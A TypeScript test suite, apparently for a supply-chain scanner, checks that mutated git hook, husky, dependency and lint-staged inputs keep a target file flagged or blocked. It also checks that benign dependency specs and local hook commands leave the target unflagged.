    // J0 (PT3): a hook-reachable target is blocked, flagged or code; never media (the floor reads only the entry).
    if (entry === undefined || !HOOK_REACHABLE_GROUPS.has(entry.group)) {
      found.push(`${label} ${carrier.name} [${chain.map((mutation) => mutation.id).join(" > ")}] -> ${describeEntry(entry)}`);
    }
  }
  return found;
}

// The carriers use in-project links and POSIX absolute git values: POSIX only (as the npm-reach link tests).
describe.skipIf(process.platform === "win32")("no mutation of a hook input makes its target normal (fail closed by construction)", () => {
  it("each carrier unmutated flags or blocks its target (the oracle's baseline)", async () => {
    expect(await failures(CARRIERS.map((carrier) => ({ carrier, chain: [] })), "base")).toEqual([]);
  });

  it("every single mutation", async () => {
    expect(await failures(singles(), "single")).toEqual([]);
  }, 120_000);

  it(`${COMBINATIONS} seeded chains of 2 or 3 mutations (seed ${SEED.toString(16)})`, async () => {
    expect(await failures(combinations(SEED, COMBINATIONS), `seed=${SEED.toString(16)}`)).toEqual([]);
  }, 120_000);
});

describe.skipIf(process.platform === "win32")("negative controls: inputs that run nothing leave the target normal", () => {
  const clean = async (carrier: Carrier, params: Params): Promise<string> => describeEntry(await reviewCase(carrier, params));
  const byName = (name: string): Carrier => {
    const carrier = CARRIERS.find((candidate) => candidate.name === name);
    if (carrier === undefined) throw new Error(name);
    return carrier;
  };

  it.each([
    "^1.2.3",
    "1.x || >=2.5.0",
    "latest",
    "",
    "npm:other@^1.0.0",
    "npm:@scope/other@2",
    "github:user/repo",
    "user/repo#v1",
    "git+https://example.com/repo.git",
    "git+ssh://git@example.com/repo.git",
    "https://example.com/pkg.tgz",
    "workspace:*",
    "workspace:^1.0.0",
    "file:../sibling",
  ])("dependency spec %j", async (spec) => {
    expect(await clean(byName("dependency"), { ...BASE, spec })).toBe("code/-/[] ");
  });

  it("a workspace pattern that does not reach the folder", async () => {
    expect(await clean(byName("workspaces"), { ...BASE, pattern: "packages/*" })).toBe("code/-/[] ");
  });

  it("a git config without hooksPath, include or a command", async () => {
    const plain: Params = { ...BASE, config: () => "[core]\n\trepositoryformatversion = 0\n\tfilemode = true\n\tbare = false\n\tignorecase = true\n" };
    expect(await clean(byName("hooksPath"), plain)).toBe("code/-/[] ");
  });

  it("an unrelated ignore rule", async () => {
    // J0: the secret file is a root JSON config (project-config), so it is flagged by its shape, never by the rule.
    expect(await clean(byName("ignore"), { ...BASE, rule: "other.json" })).toBe("flagged/-/[project-config] ");
  });

  it.each([
    "node scripts/other.js",
    "node scripts/other",
    "cd tools && node setup.js",
    "node --require=./tools/other.cjs x.js",
    "NODE_OPTIONS=--require=./tools/other.cjs node x.js",
    "zx scripts/other.mjs",
    "sh -c \"node scripts/other.js\"",
    "node ../project/scripts/other.js",
    "npx --no -- commitlint --edit \"$1\"",
    "node scripts/{other,more}.js",
    "pnpm -C tools exec node setup.js",
    "echo \"node scripts/other.js\" | sh",
    "echo \"hook for $USER\" >&2",
    "{ echo \"hook $1\"; } > /dev/null 2>&1",
  ])("a hook line that runs another script: %s", async (command) => {
    expect(await clean(byName("husky"), { ...BASE, command })).toBe("code/-/[] ");
  });

  it("a missing `:(optional)` hooksPath and no default hook", async () => {
    expect(await clean(byName("hooksPath"), { ...BASE, hooksPath: ":(optional)no-such-dir" })).toBe("code/-/[] ");
  });

  it("lint-staged with its default config", async () => {
    expect(await clean(byName("lintStaged"), { ...BASE, lintStaged: "" })).toBe("code/-/[] ");
  });
});
